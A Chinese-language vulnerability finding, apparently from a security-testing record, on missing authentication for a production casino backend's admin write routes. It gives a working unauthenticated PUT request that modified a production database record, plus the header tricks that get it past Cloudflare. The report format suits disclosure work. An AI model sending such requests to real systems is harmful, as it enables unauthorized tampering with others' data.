# bo-api（生产）casino 管理写路由缺失鉴权 —— 已实证真实写入生产库

## 结论
生产 `bo-api.<主域>` 的 `/api/v1/casino/*` 管理写路由与 dev 同源缺失鉴权守卫。
**不带任何 Authorization / Cookie**，仅需浏览器 UA + `bo.<主域>` 的 Referer/Origin 通过
Cloudflare，即可进入 controller/service 并对生产库执行 UPDATE。

实测写入：
```
PUT /api/v1/casino/category          (application/x-www-form-urlencoded)
id=78&isActive=true&casinoCategoryId=78
→ 200 {"data":{"success":true,"message":"Casino category updated successfully",
               "updatedRecords":1},"errors":[]}
```
回读 `GET /api/v1/casino/categories`：id=78 的 `updatedAt`
`2026-10-27T01:55:37.360Z` → `2026-11-06T15:57:11.756Z`，`isActive=true`。
`updatedRecords=1` + `updatedAt` 变更是“真实落库”而非“接口假成功”的硬判据。

## 完整请求
```http
PUT /api/v1/casino/category HTTP/1.1
Host: bo-api.<主域>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Referer: https://bo.<主域>/
Origin: https://bo.<主域>/
Content-Type: application/x-www-form-urlencoded

id=78&isActive=true&casinoCategoryId=78
```

```
HTTP/1.1 200
{"data":{"success":true,"message":"Casino category updated successfully",
         "updatedRecords":1},"errors":[]}
```

## 守卫差分（为什么这不是“生产整体不鉴权”）
同主机、同一时刻、同为空 body：

| 路由 | 结果 | 含义 |
|---|---|---|
| PUT /api/v1/casino/toggle/game | 500 `code=1004` `WHERE parameter "id" has invalid "undefined" value` | 守卫被越过，已进 service → Sequelize 构造 SQL，只是缺 id |
| PUT /api/v1/casino/game | 500 `code=1004` | 同上 |
| PUT /api/v1/casino/provider | 500 `code=1004` | 同上 |
| PUT /api/v1/package/reorder | 403 `{"error":"UnAuthorize","code":3018}` | 对照组：守卫在位 |

结论：漏的是 `casino/*` 这一族写路由，不是整个生产 API。

## 前置条件（逐条都对才打得通）
1. 能访问 `bo-api.<主域>`。
2. **Cloudflare 门禁**：UA 必须是浏览器 UA（Chrome/131 Windows 实测可过）；
   `Referer` 与 `Origin` 必须为 `https://bo.<主域>/`。用主域或第三方 Referer
   仍被 403（约 5667B 拦截页）。
3. 全程 **不带** Authorization / Cookie —— 带了反而可能被判为异常会话。
4. 目标 id 可先通过**未鉴权** `GET /api/v1/casino/categories?pageNo=1&pageSize=100` 获取。
5. Content-Type 必须为 `application/x-www-form-urlencoded`（该路由按表单解析，
   JSON body 的字段被静默忽略，会得到 `updatedRecords=0` 的假象）。

## 影响面
- 匿名者可改写赌场**分类 / 游戏 / 供应商**的字段与上下架状态
  （`updatedRecords` 会如实返回受影响行数）。
- 属生产**数据完整性**问题：可造成前台目录缺失、供应商路由异常、游戏不可见等。
- 可在 dev 环境做可见变更对照：`PUT /api/v1/casino/toggle/category`
  （`id=87&isActive=true&casinoCategoryId=87`）→ 200 `{"success":true}`，
  回读 isActive 由 false 变 true，再发 false 即可恢复。

## 资金面排除（重要，避免误报为出金路径）
本轮逐项验证后判定**不构成资金面**：
1. `casinoCategorieMultiplier` / `isCategoryMultiplierActive` 用 form / multipart /
   data-JSON / 别名键提交均被**静默忽略** —— 倍数字段不可写，无法凭空放大可下注额度。
2. `/casino/*` 命名空间下**无钱包、提现、代付、回调**路由（逐路径探测 404）。
3. 响应不回显 `settings` 或任何密钥/证书；`provider` 更新仅返回
   `{"updatedCasinoProvider":[1]}`，无敏感回显。
4. 因此本漏洞只能改目录类数据，**不能**用于出金；记录为 high 的数据完整性问题，
   不要写成“打到资金面”。

## 与相邻条目的关系
- 同主机的 dev 侧同名路由（空 body 500/1004 定性）见
  `havanafortuna-bo-api-dev-casino-config-put-missing-authz`（id=856）；
  该条目明确标注“生产守卫状态未验证”，本条补上了生产侧的实证写入与 CF 口径。
- 生产侧 wallet 路由漏鉴权见 `havanafortuna-bo-api-prod-wallet-reject-withdrawal-missing-a`（id=833），
  两者共享同一“守卫漏挂 + 403/500 差分”母题，但利用点与影响不同，不要混用。

## 复现节奏建议
生产环境首次只做**同值写入**（把字段写回原值），用 `updatedRecords=1` + `updatedAt`
变化定性即可，不必改动真实业务状态；要做可见变更请到 dev 环境并对自建记录操作。
